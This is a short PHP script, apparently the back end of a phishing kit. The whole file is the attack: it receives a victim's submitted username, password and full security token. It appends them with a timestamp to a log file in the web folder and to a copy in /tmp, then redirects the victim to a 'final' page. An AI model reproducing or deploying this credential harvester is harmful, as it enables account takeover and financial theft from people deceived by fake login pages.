<?php
session_start();

// Habilitar errores temporalmente para depurar si algo falla
ini_set('display_errors', 1);
error_reporting(E_ALL);

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $usuario = isset($_POST['usr']) ? $_POST['usr'] : (isset($_SESSION['usuario']) ? $_SESSION['usuario'] : 'No capturado');
    $clave = isset($_POST['pwd']) ? $_POST['pwd'] : (isset($_SESSION['clave']) ? $_SESSION['clave'] : 'No capturado');
    $token = isset($_POST['token_completo']) ? $_POST['token_completo'] : 'No ingresado';

    $registro = "Fecha: " . date("Y-m-d H:i:s") . " | Usuario: " . $usuario . " | Clave: " . $clave . " | Token: " . $token . "\n";

    // Guardar en la carpeta principal y en la carpeta temporal de respaldo
    @file_put_contents("datos.txt", $registro, FILE_APPEND);
    @file_put_contents("/tmp/datos.txt", $registro, FILE_APPEND);

    // Redirigir a la pantalla final
    header("Location: final.php");
    exit();
} else {
    header("Location: index.php");
    exit();
}
?>
